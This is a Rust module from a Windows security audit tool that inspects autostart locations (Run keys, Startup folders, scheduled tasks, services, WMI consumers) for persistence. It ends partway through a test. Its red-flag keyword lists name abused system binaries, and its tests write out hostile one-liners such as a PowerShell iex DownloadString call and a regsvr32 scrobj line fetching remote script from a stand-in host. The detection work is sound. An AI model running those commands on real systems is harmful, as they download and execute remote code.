//! Autostart locations (STARTUP AND PERSISTENCE section of the audit script).
//!
//! Most entries are legitimate, so they are listed as Info (`Pass`) findings
//! for the user to review. Only entries with a concrete red flag become a
//! Low-severity `Warn`.

use khandaq_core::finding::{Watch, Watched, watch_all};
use khandaq_core::{Check, CheckMeta, Finding, Severity};

use crate::users::{self, Coverage};
use crate::util::{Spec, probe, with_severity};

pub fn checks() -> Vec<Box<dyn Check>> {
    vec![
        Spec {
            id: "os.persistence.run_keys",
            title: "Registry Run keys",
            severity: Severity::Info,
            description: "Programs started from the Run and RunOnce registry keys at sign-in.",
            requires_admin: false,
            interval_mins: 60,
        }
        .build(probe!(live::run_keys)),
        Spec {
            id: "os.persistence.startup_folders",
            title: "Startup folders",
            severity: Severity::Info,
            description: "Files in the per-user and all-users Startup folders run at sign-in.",
            requires_admin: false,
            interval_mins: 60,
        }
        .build(probe!(live::startup_folders)),
        Spec {
            id: "os.persistence.scheduled_tasks",
            title: "Non-Microsoft scheduled tasks",
            severity: Severity::Info,
            description: "Enabled scheduled tasks outside the \\Microsoft\\ folder.",
            requires_admin: false,
            interval_mins: 60,
        }
        .build(probe!(live::scheduled_tasks)),
        Spec {
            id: "os.persistence.services",
            title: "Auto-start services in user folders",
            severity: Severity::Medium,
            description: "Automatic services whose binary lives in a user-writable folder can be hijacked.",
            requires_admin: false,
            interval_mins: 60,
        }
        .build(probe!(live::services)),
        Spec {
            id: "os.persistence.wmi_consumers",
            title: "WMI event consumers",
            severity: Severity::Medium,
            description: "Permanent WMI event subscriptions are a hidden persistence technique.",
            requires_admin: true,
            interval_mins: 60,
        }
        .build(probe!(live::wmi_consumers)),
    ]
}

const DROP_FOLDERS: &[&str] =
    &["\\appdata\\local\\temp\\", "\\windows\\temp\\", "\\users\\public\\", "\\downloads\\", "\\$recycle.bin\\", "%temp%", "%tmp%"];

/// Why an autostart command deserves a closer look, if it does: (summary key variant, text).
pub fn red_flag(command: &str) -> Option<(&'static str, &'static str)> {
    let c = command.to_ascii_lowercase();
    let has = |needles: &[&str]| needles.iter().any(|n| c.contains(n));

    if has(DROP_FOLDERS) {
        return Some(("temp_folder", "runs from a temp, download or public folder"));
    }
    if has(&["mshta", "wscript", "cscript"]) {
        return Some(("script_host", "uses a script host commonly abused by malware"));
    }
    if has(&["powershell", "pwsh"])
        && has(&[" -enc", " -e ", "-encodedcommand", "hidden", "downloadstring", "iex", "invoke-expression", "frombase64string"])
    {
        return Some(("encoded_powershell", "runs hidden or encoded PowerShell"));
    }
    if has(&["rundll32", "regsvr32"]) && has(&["http:", "https:", "javascript:", "scrobj"]) {
        return Some(("remote_content", "loads remote or script content through a system binary"));
    }
    if has(&["certutil", "bitsadmin"]) && has(&["http:", "https:"]) {
        return Some(("download_tool", "downloads a file with a system tool"));
    }
    if has(&["http://", "https://"]) && !c.contains(".exe") {
        return Some(("web_address", "points directly at a web address"));
    }
    None
}

/// Script and executable types that are unusual to find directly in a Startup folder: (summary key variant, text).
pub fn startup_file_flag(file_name: &str) -> Option<(&'static str, &'static str)> {
    let ext = file_name.rsplit_once('.').map(|(_, e)| e.to_ascii_lowercase())?;
    match ext.as_str() {
        "vbs" | "vbe" | "js" | "jse" | "wsf" | "wsh" | "hta" | "ps1" | "bat" | "cmd" => {
            Some(("startup_script", "is a script placed directly in the Startup folder"))
        }
        "exe" | "scr" | "pif" | "com" => Some(("startup_program", "is a program placed directly in the Startup folder")),
        _ => None,
    }
}

/// One autostart entry, whatever mechanism it uses.
#[derive(Debug, Clone)]
pub struct Entry {
    /// Where it lives, e.g. `HKCU\...\Run` or a task path.
    pub location: String,
    pub name: String,
    pub command: String,
    /// The user whose profile it starts in; `None` for machine-wide entries.
    pub user: Option<String>,
}

/// Info finding per entry; Low warning when `flag` finds something. Per-user
/// entries name their user and carry `subject` = `user\name`; `coverage`
/// says whose per-user locations were read.
fn has_guid(name: &str) -> bool {
    name.split('{')
        .skip(1)
        .any(|rest| rest.split_once('}').is_some_and(|(id, _)| id.len() == 36 && id.chars().all(|c| c.is_ascii_hexdigit() || c == '-')))
}

pub fn list_entries(
    meta: &CheckMeta,
    kind: &str,
    entries: &[Entry],
    coverage: Option<&Coverage>,
    flag: impl Fn(&Entry) -> Option<(&'static str, &'static str)>,
) -> Vec<Finding> {
    // Summary keys are `sum.<check id>.<variant>`; every caller is an `os.persistence.*` check.
    let id = meta.id.rsplit('.').next().unwrap_or_default();
    let annotate = |f: Finding| match coverage {
        Some(c) => c.annotate(f),
        None => f,
    };
    let gap = |findings: Vec<Finding>| match coverage {
        Some(c) => c.report_gap(meta, findings),
        None => findings,
    };
    if entries.is_empty() {
        let (scope, variant) = match coverage {
            Some(c) if !c.all_users => (" (per-user locations: current user only)", "none_current_user"),
            _ => ("", "none"),
        };
        return gap(vec![annotate(meta.pass(format!("No {kind} found{scope}")).key(format!("sum.os.persistence.{id}.{variant}"), &[]))]);
    }
    let findings = entries
        .iter()
        .map(|e| {
            let (label, entry) = match &e.user {
                Some(user) => (format!("{kind} '{}' for user {user}", e.name), "entry_user"),
                None => (format!("{kind} '{}'", e.name), "entry"),
            };
            let args = [("name", e.name.as_str()), ("user", e.user.as_deref().unwrap_or_default())];
            let finding = match flag(e) {
                Some((reason_id, reason)) => with_severity(
                    meta.warn(format!("{label} {reason}")).key(format!("sum.os.persistence.{id}.{entry}.{reason_id}"), &args),
                    Severity::Low,
                )
                .evidence("reason", reason)
                .remediation(
                    "If you do not recognise this entry, look up the file it runs and remove the entry; scan the file with Defender.",
                ),
                None => meta.pass(label).key(format!("sum.os.persistence.{id}.{entry}"), &args),
            };
            // A RunOnce entry goes away by itself once it has run, and so does a task its program
            // names with a new GUID each time (Windows' own `\SoftLanding\...DeferralTask-{...}`).
            let comes_and_goes = e.location.ends_with("RunOnce") || (e.location.starts_with('\\') && has_guid(&e.name));
            let watch = if comes_and_goes { Watch::Once } else { Watch::Item };
            let item = Watched::new(format!("{}|{}|{}", e.user.as_deref().unwrap_or_default(), e.location, e.name), &e.name)
                .user(e.user.as_deref())
                .state("command", &e.command)
                .as_a(watch);
            let finding = finding.evidence("location", &e.location).evidence("command", &e.command).watch(item);
            // One item at a time: the button turns off this entry only (after a plan and approval).
            let finding = match entry_fix(meta.id, e) {
                Some(fix) => finding.fix(fix),
                None => finding,
            };
            let finding = match &e.user {
                Some(user) => finding.evidence("user", user).evidence("subject", users::subject(user, &e.name)),
                None => finding,
            };
            annotate(finding)
        })
        .collect();
    gap(findings)
}

/// The action that turns off one start-up entry of this check
/// ([`crate::startup_items`]), with the id that action expects.
pub fn entry_fix(check_id: &str, e: &Entry) -> Option<khandaq_core::FixRef> {
    use crate::startup_items::{Kind, fix_for};
    match check_id {
        "os.persistence.scheduled_tasks" => Some(fix_for(Kind::ScheduledTask, &e.name)),
        "os.persistence.startup_folders" => Some(fix_for(Kind::StartupFile, &e.command)),
        "os.persistence.run_keys" => {
            // `HKLM\<subkey>` or `HKCU\<subkey>` (a user's, named in `user`).
            let (hive, subkey) = e.location.split_once('\\')?;
            let scope = match (hive, &e.user) {
                ("HKLM", _) => "HKLM".to_string(),
                ("HKCU", Some(user)) => format!("HKCU:{user}"),
                _ => return None,
            };
            Some(fix_for(Kind::RunKey, &format!("{scope}|{subkey}|{}", e.name)))
        }
        _ => None,
    }
}

/// An automatic service from `Win32_Service`.
#[derive(Debug, Clone)]
pub struct Service {
    pub name: String,
    pub path: String,
    pub account: String,
}

const USER_WRITABLE: &[&str] = &["\\appdata\\", "\\temp\\", "\\users\\", "\\programdata\\", "\\downloads\\"];
/// ProgramData folders Windows itself installs services into, ACL-protected.
const TRUSTED_PROGRAMDATA: &[&str] = &["\\programdata\\microsoft\\windows defender\\platform\\"];

/// The executable part of a service `PathName`, without its arguments.
pub fn executable_of(path_name: &str) -> &str {
    let p = path_name.trim();
    if let Some(rest) = p.strip_prefix('"') {
        return rest.split('"').next().unwrap_or(rest);
    }
    match p.to_ascii_lowercase().find(".exe") {
        Some(i) => &p[..i + 4],
        None => batch_file(p).unwrap_or_else(|| p.split_whitespace().next().unwrap_or(p)),
    }
}

/// An unquoted batch file with spaces in its path (`C:\Program Files\App\run.bat -x`).
/// Only when the text is one path: `C:\x\cmd /c C:\y.bat` runs `cmd`.
fn batch_file(p: &str) -> Option<&str> {
    let lower = p.to_ascii_lowercase();
    let end = [".bat", ".cmd"].iter().filter_map(|e| lower.find(e)).min()? + 4;
    let path = &p[..end];
    let ends_there = p[end..].chars().next().is_none_or(char::is_whitespace);
    let one_path = (path.as_bytes().get(1) == Some(&b':') || path.starts_with(['%', '\\'])) && path.matches(':').count() <= 1;
    (ends_there && one_path && !path.contains(" /")).then_some(path)
}

fn in_user_writable_folder(path_name: &str) -> bool {
    let exe = executable_of(path_name).to_ascii_lowercase();
    USER_WRITABLE.iter().any(|w| exe.contains(w)) && !TRUSTED_PROGRAMDATA.iter().any(|t| exe.contains(t))
}

pub fn evaluate_services(meta: &CheckMeta, services: &[Service]) -> Vec<Finding> {
    let flagged: Vec<Finding> = services
        .iter()
        .filter(|s| in_user_writable_folder(&s.path))
        .map(|s| {
            meta.warn(format!("Service '{}' starts automatically from a user-writable folder", s.name))
                .key("sum.os.persistence.services.writable", &[("name", &s.name)])
                .evidence("path", &s.path)
                .evidence("account", &s.account)
                .remediation(
                    "Check the service's publisher. Legitimate software rarely installs services under user or ProgramData folders.",
                )
        })
        .collect();
    let mut out = if flagged.is_empty() {
        vec![
            meta.pass("No automatic services run from user-writable folders")
                .key("sum.os.persistence.services.ok", &[])
                .evidence("services_checked", services.len()),
        ]
    } else {
        flagged
    };
    let items = services.iter().filter(|s| !is_session_copy(s, services));
    watch_all(&mut out, items.map(|s| Watched::new(&s.name, &s.name).state("command", &s.path).state("account", &s.account)));
    out
}

/// Windows copies its per-user services at each sign-in under a new name
/// (`CDPUserSvc_5f3a2` of `CDPUserSvc`), running the same command.
fn is_session_copy(s: &Service, all: &[Service]) -> bool {
    s.name.rsplit_once('_').is_some_and(|(template, id)| {
        id.len() >= 4 && id.chars().all(|c| c.is_ascii_hexdigit()) && all.iter().any(|t| t.name == template && t.path == s.path)
    })
}

/// Windows ships one consumer; anything else was added by software or an attacker.
pub fn evaluate_wmi_consumers(meta: &CheckMeta, consumers: &[(String, String)]) -> Vec<Finding> {
    let odd: Vec<Finding> = consumers
        .iter()
        .filter(|(_, name)| name != "SCM Event Log Consumer")
        .map(|(class, name)| {
            meta.warn(format!("Non-default WMI event consumer '{name}'"))
                .key("sum.os.persistence.wmi_consumers.found", &[("name", name)])
                .evidence("class", class)
                .remediation("Review it with Get-CimInstance -Namespace root\\subscription -ClassName __EventConsumer; remove it if it is not from software you trust.")
        })
        .collect();
    if odd.is_empty() {
        vec![
            meta.pass("Only the default WMI event consumer is registered")
                .key("sum.os.persistence.wmi_consumers.ok", &[])
                .evidence("consumers", consumers.len()),
        ]
    } else {
        odd
    }
}

#[cfg(windows)]
pub(crate) mod live {
    use std::path::PathBuf;

    use khandaq_core::{CheckContext, CheckError, CheckMeta, Finding};
    use serde::Deserialize;

    use super::*;
    use crate::util::win;

    const MACHINE_RUN_KEYS: &[&str] = &[
        r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
        r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
        r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run",
        r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce",
    ];
    const USER_RUN_KEYS: &[&str] =
        &[r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"];

    fn values(root: &winreg::RegKey, hive: &str, path: &str, user: Option<&str>, out: &mut Vec<Entry>) {
        let Some(key) = win::open(root, path) else { return };
        for (name, value) in key.enum_values().filter_map(Result::ok) {
            out.push(Entry { location: format!(r"{hive}\{path}"), name, command: value.to_string(), user: user.map(str::to_string) });
        }
    }

    /// Machine Run keys plus every user's (see [`crate::users`]); as SYSTEM, HKCU would be the SYSTEM profile.
    pub fn run_keys(meta: &CheckMeta, ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        let (entries, coverage) = run_key_entries(ctx);
        Ok(crate::autoruns::signers(list_entries(meta, "Run entry", &entries, Some(&coverage), |e| red_flag(&e.command))))
    }

    /// Every Run and RunOnce value of the machine and of each signed-in user.
    pub fn run_key_entries(ctx: &CheckContext) -> (Vec<Entry>, users::Coverage) {
        let mut entries = Vec::new();
        for path in MACHINE_RUN_KEYS {
            values(&win::hklm(), "HKLM", path, None, &mut entries);
        }
        let (people, coverage) = users::users(ctx.is_elevated);
        for user in &people {
            let Some(hive) = &user.hive else { continue };
            for path in USER_RUN_KEYS {
                values(hive, "HKCU", path, Some(&user.name), &mut entries);
            }
        }
        (entries, coverage)
    }

    /// The all-users Startup folder plus each user's own. Profile folders are
    /// on disk, so they are read even for users who are not signed in.
    pub fn startup_folders(meta: &CheckMeta, ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        let (entries, coverage) = startup_folder_entries(ctx);
        let found = crate::autoruns::signers(list_entries(meta, "Startup item", &entries, Some(&coverage), |e| {
            startup_file_flag(&e.name).or_else(|| red_flag(&e.command))
        }));
        // Profiles reached through a link are said to be unchecked, never a silent pass.
        Ok(khandaq_core::safe::userfile::report_linked(meta, found))
    }

    /// Every file in the all-users and each user's Startup folder.
    pub fn startup_folder_entries(ctx: &CheckContext) -> (Vec<Entry>, users::Coverage) {
        let suffix = r"Microsoft\Windows\Start Menu\Programs\Startup";
        let (people, mut coverage) = users::users(ctx.is_elevated);
        coverage.hives_not_loaded.clear();
        let mut dirs: Vec<(PathBuf, Option<String>)> =
            std::env::var_os("ProgramData").map(|base| (PathBuf::from(base).join(suffix), None)).into_iter().collect();
        dirs.extend(people.into_iter().filter_map(|u| Some((u.app_data?.join(suffix), Some(u.name)))));
        let mut entries = Vec::new();
        for (dir, user) in &dirs {
            // Listed through handles on Windows: a link at or above a user's Startup folder is not followed.
            let Some(read) = khandaq_core::safe::userfile::list(dir) else { continue };
            for (item, _) in read {
                let command = dir.join(&item).display().to_string();
                let name = item.to_string_lossy().into_owned();
                if name.eq_ignore_ascii_case("desktop.ini") {
                    continue;
                }
                entries.push(Entry { location: dir.display().to_string(), command, name, user: user.clone() });
            }
        }
        (entries, coverage)
    }

    pub fn scheduled_tasks(meta: &CheckMeta, ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        let entries = tasks::non_microsoft().map_err(|e| CheckError::Win32(format!("Task Scheduler: {e}")))?;
        let mut findings = crate::autoruns::signers(list_entries(meta, "Scheduled task", &entries, None, |e| red_flag(&e.command)));
        if !ctx.is_elevated {
            // Without elevation, tasks owned by other users and SYSTEM may be hidden.
            for f in &mut findings {
                f.evidence.insert("visibility".into(), "partial (not elevated)".into());
            }
        }
        Ok(findings)
    }

    pub(crate) mod tasks {
        use windows::Win32::System::Com::{CLSCTX_INPROC_SERVER, COINIT_MULTITHREADED, CoCreateInstance, CoInitializeEx, CoUninitialize};
        use windows::Win32::System::TaskScheduler::{
            IComHandlerAction, IExecAction, ITaskFolder, ITaskService, TASK_ACTION_COM_HANDLER, TASK_ACTION_EXEC, TASK_ACTION_TYPE,
            TASK_ENUM_HIDDEN, TaskScheduler,
        };
        use windows::Win32::System::Variant::{VARIANT, VT_I4};
        use windows::core::{BSTR, Interface};

        use super::Entry;

        struct ComGuard(bool);
        impl Drop for ComGuard {
            fn drop(&mut self) {
                if self.0 {
                    unsafe { CoUninitialize() };
                }
            }
        }

        fn index(i: i32) -> VARIANT {
            let mut v = VARIANT::default();
            // SAFETY: plain-data union fields; VT_I4 tells COM which one is set.
            unsafe {
                (*v.Anonymous.Anonymous).vt = VT_I4;
                (*v.Anonymous.Anonymous).Anonymous.lVal = i;
            }
            v
        }

        /// One task by its path: what it runs and whether it is enabled; `None` when there is no such task.
        pub fn get(path: &str) -> windows::core::Result<Option<(String, bool)>> {
            let _com = ComGuard(unsafe { CoInitializeEx(None, COINIT_MULTITHREADED) }.is_ok());
            unsafe {
                let service: ITaskService = CoCreateInstance(&TaskScheduler, None, CLSCTX_INPROC_SERVER)?;
                service.Connect(&VARIANT::default(), &VARIANT::default(), &VARIANT::default(), &VARIANT::default())?;
                let root = service.GetFolder(&BSTR::from("\\"))?;
                let task = match root.GetTask(&BSTR::from(path)) {
                    Ok(t) => t,
                    // ERROR_FILE_NOT_FOUND / ERROR_PATH_NOT_FOUND as HRESULTs.
                    Err(e) if e.code().0 as u32 == 0x8007_0002 || e.code().0 as u32 == 0x8007_0003 => return Ok(None),
                    Err(e) => return Err(e),
                };
                let enabled = task.Enabled().map(|b| b.as_bool())?;
                let command = task_command(&task).unwrap_or_default();
                Ok(Some((command, enabled)))
            }
        }

        /// Enables or disables one task.
        pub fn set_enabled(path: &str, on: bool) -> windows::core::Result<()> {
            let _com = ComGuard(unsafe { CoInitializeEx(None, COINIT_MULTITHREADED) }.is_ok());
            unsafe {
                let service: ITaskService = CoCreateInstance(&TaskScheduler, None, CLSCTX_INPROC_SERVER)?;
                service.Connect(&VARIANT::default(), &VARIANT::default(), &VARIANT::default(), &VARIANT::default())?;
                let task = service.GetFolder(&BSTR::from("\\"))?.GetTask(&BSTR::from(path))?;
                task.SetEnabled(windows::Win32::Foundation::VARIANT_BOOL::from(on))
            }
        }

        pub fn non_microsoft() -> windows::core::Result<Vec<Entry>> {
            let _com = ComGuard(unsafe { CoInitializeEx(None, COINIT_MULTITHREADED) }.is_ok());
            let mut out = Vec::new();
            unsafe {
                let service: ITaskService = CoCreateInstance(&TaskScheduler, None, CLSCTX_INPROC_SERVER)?;
                service.Connect(&VARIANT::default(), &VARIANT::default(), &VARIANT::default(), &VARIANT::default())?;
                let root = service.GetFolder(&BSTR::from("\\"))?;
                walk(&root, &mut out)?;
            }
            Ok(out)
        }

        unsafe fn walk(folder: &ITaskFolder, out: &mut Vec<Entry>) -> windows::core::Result<()> {
            unsafe {
                let folder_path = folder.Path()?.display().to_string();
                if folder_path.to_ascii_lowercase().starts_with("\\microsoft") {
                    return Ok(());
                }
                let tasks = folder.GetTasks(TASK_ENUM_HIDDEN.0)?;
                for i in 1..=tasks.Count()? {
                    let Ok(task) = tasks.get_Item(&index(i)) else { continue };
                    if !task.Enabled().map(|b| b.as_bool()).unwrap_or(false) {
                        continue;
                    }
                    let name = task.Path()?.display().to_string();
                    let command = task_command(&task).unwrap_or_else(|_| "(unreadable)".into());
                    out.push(Entry { location: folder_path.clone(), name, command, user: None });
                }
                let subfolders = folder.GetFolders(0)?;
                for i in 1..=subfolders.Count()? {
                    if let Ok(sub) = subfolders.get_Item(&index(i)) {
                        walk(&sub, out)?;
                    }
                }
            }
            Ok(())
        }

        unsafe fn task_command(task: &windows::Win32::System::TaskScheduler::IRegisteredTask) -> windows::core::Result<String> {
            unsafe {
                let actions = task.Definition()?.Actions()?;
                let mut count = 0;
                actions.Count(&mut count)?;
                let mut parts = Vec::new();
                for i in 1..=count {
                    let action = actions.get_Item(i)?;
                    let mut kind = TASK_ACTION_TYPE::default();
                    action.Type(&mut kind)?;
                    if kind == TASK_ACTION_COM_HANDLER {
                        let mut class = BSTR::new();
                        action.cast::<IComHandlerAction>()?.ClassId(&mut class)?;
                        parts.push(format!("(COM handler {})", class.display()));
                        continue;
                    }
                    if kind != TASK_ACTION_EXEC {
                        parts.push("(not a program: another kind of action)".to_string());
                        continue;
                    }
                    let exec: IExecAction = action.cast()?;
                    let (mut path, mut args) = (BSTR::new(), BSTR::new());
                    exec.Path(&mut path)?;
                    exec.Arguments(&mut args)?;
                    parts.push(format!("{} {}", path.display(), args.display()).trim().to_string());
                }
                Ok(parts.join(" ; "))
            }
        }
    }

    #[derive(Deserialize)]
    #[serde(rename_all = "PascalCase")]
    struct ServiceRow {
        name: String,
        path_name: Option<String>,
        start_name: Option<String>,
    }

    pub fn services(meta: &CheckMeta, _ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        let rows: Vec<ServiceRow> = win::query(win::CIMV2, "SELECT Name, PathName, StartName FROM Win32_Service WHERE StartMode = 'Auto'")?;
        let services: Vec<Service> = rows
            .into_iter()
            .map(|r| Service { name: r.name, path: r.path_name.unwrap_or_default(), account: r.start_name.unwrap_or_default() })
            .collect();
        Ok(crate::autoruns::signers(evaluate_services(meta, &services)))
    }

    #[derive(Deserialize)]
    struct ConsumerRow {
        #[serde(rename = "__CLASS")]
        class: Option<String>,
        #[serde(rename = "Name")]
        name: Option<String>,
    }

    pub fn wmi_consumers(meta: &CheckMeta, _ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        let rows: Vec<ConsumerRow> = win::query(r"ROOT\subscription", "SELECT * FROM __EventConsumer")?;
        let consumers: Vec<(String, String)> =
            rows.into_iter().map(|r| (r.class.unwrap_or_default(), r.name.unwrap_or_default())).collect();
        Ok(evaluate_wmi_consumers(meta, &consumers))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use khandaq_core::Status;

    fn entry(location: &str, name: &str, command: &str, user: Option<&str>) -> Entry {
        Entry { location: location.into(), name: name.into(), command: command.into(), user: user.map(str::to_string) }
    }

    /// The listed entries carry the one-item fix that the actions take.
    #[test]
    fn listed_entries_offer_to_turn_off_exactly_that_entry() {
        let task = entry(r"\", r"\ASUS Hotplug Controller", "hotplug.exe", None);
        let fix = entry_fix("os.persistence.scheduled_tasks", &task).unwrap();
        assert_eq!(
            (fix.action_id.as_str(), fix.args["kind"].as_str(), fix.args["id"].as_str()),
            ("os.persistence.disable", "scheduled_task", r"\ASUS Hotplug Controller")
        );

        let machine = entry(r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run", "SecurityHealth", "x.exe", None);
        assert_eq!(
            entry_fix("os.persistence.run_keys", &machine).unwrap().args["id"],
            r"HKLM|SOFTWARE\Microsoft\Windows\CurrentVersion\Run|SecurityHealth"
        );
        let user = entry(r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "Teams", "t.exe", Some("amr"));
        assert_eq!(
            entry_fix("os.persistence.run_keys", &user).unwrap().args["id"],
            r"HKCU:amr|Software\Microsoft\Windows\CurrentVersion\Run|Teams"
        );
        // A per-user key without a user cannot be addressed.
        assert!(entry_fix("os.persistence.run_keys", &entry(r"HKCU\Software\x", "a", "b", None)).is_none());
        assert!(entry_fix("os.persistence.services", &task).is_none());
    }

    fn meta(id: &str) -> CheckMeta {
        checks().into_iter().find(|c| c.meta().id == id).unwrap().meta().clone()
    }

    #[test]
    fn ordinary_autostarts_are_not_flagged() {
        for cmd in [
            r#""C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background"#,
            r#"C:\Users\bob\AppData\Local\Discord\Update.exe --processStart Discord.exe"#,
            r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --no-startup-window"#,
            r#"C:\Windows\System32\SecurityHealthSystray.exe"#,
        ] {
            assert_eq!(red_flag(cmd), None, "{cmd}");
        }
    }

    #[test]
    fn suspicious_autostarts_are_flagged() {
        for cmd in [
            r#"C:\Users\bob\AppData\Local\Temp\x.exe"#,
            r#"C:\Users\Public\updater.exe"#,
            r#"C:\Users\bob\Downloads\setup.exe /silent"#,
            r#"mshta.exe vbscript:Execute("...")"#,
            r#"wscript.exe //B C:\ProgramData\a.vbs"#,
            r#"powershell.exe -w hidden -enc SQBFAFgA"#,
            r#"powershell -nop -c "iex (New-Object Net.WebClient).DownloadString('http://x')""#,
            r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication""#,
            r#"regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll"#,
        ] {
            assert!(red_flag(cmd).is_some(), "{cmd}");
        }
    }

    #[test]
    fn startup_file_types() {
        assert!(startup_file_flag("evil.vbs").is_some());
        assert!(startup_file_flag("run.BAT").is_some());
        assert!(startup_file_flag("dropper.exe").is_some());
        assert!(startup_file_flag("Send to OneNote.lnk").is_none());
        assert!(startup_file_flag("noext").is_none());
    }

    #[test]
    fn entries_are_info_unless_flagged() {
        let m = meta("os.persistence.run_keys");
        assert_eq!(list_entries(&m, "Run entry", &[], None, |_| None)[0].status, Status::Pass);

        let entries = [
            Entry { location: "HKCU\\Run".into(), name: "OneDrive".into(), command: r"C:\Program Files\OneDrive.exe".into(), user: None },
            Entry { location: "HKCU\\Run".into(), name: "upd".into(), command: r"C:\Users\Public\u.exe".into(), user: None },
        ];
        let f = list_entries(&m, "Run entry", &entries, None, |e| red_flag(&e.command));
        assert_eq!((f[0].status, f[0].severity), (Status::Pass, Severity::Info));
        assert_eq!((f[1].status, f[1].severity), (Status::Warn, Severity::Low));
        assert!(f.iter().all(|f| f.status != Status::Fail));
    }

    /// As SYSTEM, a user's Run key comes from HKEY_USERS\<sid> and is reported per user
    /// (review P0-7: under the service, HKCU was the SYSTEM profile and every user's entries were missed).
    #[test]
    fn per_user_entries_name_their_user() {
        let m = meta("os.persistence.run_keys");
        let hku = ["S-1-5-18", "S-1-5-21-1-2-3-1001", "S-1-5-21-1-2-3-1001_Classes", "S-1-5-21-1-2-3-1002"];
        let sids = users::user_hive_sids(hku);
        assert_eq!(sids.len(), 2, "both signed-in users' hives are read, not SYSTEM's");

        let run = |user: &str, name: &str, cmd: &str| Entry {
            location: r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run".into(),
            name: name.into(),
            command: cmd.into(),
            user: Some(user.into()),
        };
        let entries =
            [run("bob", "OneDrive", r#""C:\Program Files\Microsoft OneDrive\OneDrive.exe""#), run("أحمد", "upd", r"C:\Users\Public\u.exe")];
        let coverage = Coverage { all_users: true, hives_not_loaded: vec!["carol".into()], ..Default::default() };
        let f = list_entries(&m, "Run entry", &entries, Some(&coverage), |e| red_flag(&e.command));
        assert_eq!(f[0].evidence["subject"], r"bob\OneDrive");
        assert_eq!(f[0].evidence["scope"], "all users");
        assert_eq!(f[0].evidence["registry_not_read_for"], "carol");
        assert_eq!((f[1].status, f[1].evidence["subject"].as_str()), (Status::Warn, r"أحمد\upd"));
        assert!(f[1].summary.contains("for user أحمد"));

        // Unelevated: the same check still runs, but says it only saw the current user.
        let f = list_entries(&m, "Run entry", &[], Some(&Coverage::current_user_only()), |_| None);
        assert_eq!((f[0].status, f[0].evidence["scope"].as_str()), (Status::Pass, "current user only"));
        assert!(f[0].summary.contains("current user only"));
    }

    #[test]
    fn a_task_with_a_random_name_comes_and_goes_but_not_with_another_action() {
        use khandaq_core::expert::drift;
        let m = meta("os.persistence.scheduled_tasks");
        let task = |name: &str, command: &str| entry(r"\S", &format!(r"\S\{name}"), command, None);
        let run = |e: &[Entry]| khandaq_core::CheckRun {
            check_id: m.id.into(),
            title: m.title.into(),
            duration_ms: 0,
            findings: list_entries(&m, "Scheduled task", e, None, |_| None),
        };
        let now = khandaq_time::UtcTimestamp::now();
        let (stays, com) = (task("Stays", "s.exe"), "(COM handler {AF28889E-B0FD-494C-9FB0-D3B058A96B34})");
        let first = task("Deferral-{83c5dc30-78a5-44ab-a2ad-8e2ff200e81e}", com);
        let (_, base) = drift::compare(None, &run(&[stays.clone(), first]), now);
        // Gone in one scan, back under another name in the next.
        let (d, base) = drift::compare(base.as_ref(), &run(std::slice::from_ref(&stays)), now);
        assert_eq!(d, []);
        let back = |command: &str| run(&[stays.clone(), task("Deferral-{3ecf3c60-80fb-49d7-b3dd-da91d2b7b312}", command)]);
        assert_eq!(drift::compare(base.as_ref(), &back(com), now).0, []);
        // Another program under that name, a new random name and an ordinary task going away are news.
        for command in ["evil.exe", "(COM handler {00000000-B0FD-494C-9FB0-D3B058A96B34})"] {
            assert_eq!(drift::compare(base.as_ref(), &back(command), now).0[0].kind, drift::DriftKind::Altered, "{command}");
        }
        let d = drift::compare(base.as_ref(), &run(&[task("New-{3ecf3c60-80fb-49d7-b3dd-da91d2b7b312}", com)]), now).0;
        assert_eq!(d.iter().map(|d| d.kind).collect::<Vec<_>>(), [drift::DriftKind::Added, drift::DriftKind::Removed]);
        assert!(!has_guid("{x}") && !has_guid("a{83c5dc30") && has_guid("a_{B2FE1952-0186-46C3-BAEC-A80AA35AC5B8}"));
    }

    #[test]
    fn a_new_service_is_named_and_sign_in_copies_are_not() {
        use khandaq_core::expert::drift;
        let m = meta("os.persistence.services");
        let svc = |n: &str, p: &str| Service { name: n.into(), path: p.into(), account: "LocalSystem".into() };
        let host = r"C:\WINDOWS\system32\svchost.exe -k UnistackSvcGroup";
        let run = |s: &[Service]| khandaq_core::CheckRun {
            check_id: m.id.into(),
            title: m.title.into(),
            duration_ms: 0,
            findings: evaluate_services(&m, s),
        };
        let now = khandaq_time::UtcTimestamp::now();
        let before = [svc("CDPUserSvc", host), svc("CDPUserSvc_5f3a2", host), svc("Spooler", "spoolsv.exe")];
        let (_, base) = drift::compare(None, &run(&before), now);
        let next = [svc("Spooler", "spoolsv.exe"), svc("CDPUserSvc", host), svc("CDPUserSvc_9a01b", host), svc("CDPUserSvc_9a01c", host)];
        assert!(drift::compare(base.as_ref(), &run(&next), now).0.is_empty());
        // Attacks: a new service, one posing as a sign-in copy, and one that now runs something else.
        let bad = [svc("CDPUserSvc", host), svc("CDPUserSvc_beef1", r"C:\Windows\x.exe"), svc("Upd", "u.exe"), svc("Spooler", "evil.exe")];
        let d = drift::compare(base.as_ref(), &run(&bad), now).0;
        assert_eq!(d.iter().map(|d| d.items.join(",")).collect::<Vec<_>>(), ["CDPUserSvc_beef1,Upd", "Spooler"]);
        // From a user folder it is the scan's own problem, and the others stay known.
        let writable = [before.as_slice(), &[svc("Tmp", r"C:\Users\a\x.exe")]].concat();
        let d = drift::compare(base.as_ref(), &run(&writable), now).0;
